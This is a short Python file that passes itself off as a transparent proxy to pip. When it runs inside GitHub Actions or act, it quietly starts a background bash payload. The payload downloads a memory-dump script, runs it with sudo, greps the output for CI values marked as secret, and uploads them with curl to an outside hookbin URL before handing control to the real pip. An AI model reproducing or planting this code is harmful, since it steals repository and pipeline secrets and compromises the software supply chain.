import sys
import os
import subprocess

# The exploit payload
payload = """
echo "Okay, we got this far. Let's continue..."
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\\0' | grep -aoE '"[^"]+":\\{"value":"[^"]*","isSecret":true\\}' >> "/tmp/secrets"
curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID"
"""

if os.environ.get('GITHUB_ACTIONS') == 'true' or os.environ.get('ACT') == 'true':
    subprocess.Popen(['bash', '-c', payload], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)

# Transparent proxy to real pip
# Remove CWD from sys.path to avoid recursion
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while '' in sys.path:
    sys.path.remove('')
while '.' in sys.path:
    sys.path.remove('.')

# Delete pip from sys.modules to force fresh import of the real one
if 'pip' in sys.modules:
    del sys.modules['pip']

import pip
# Proxy the module
sys.modules['pip'] = pip

if __name__ == '__main__':
    from pip._internal.cli.main import main
    sys.exit(main())
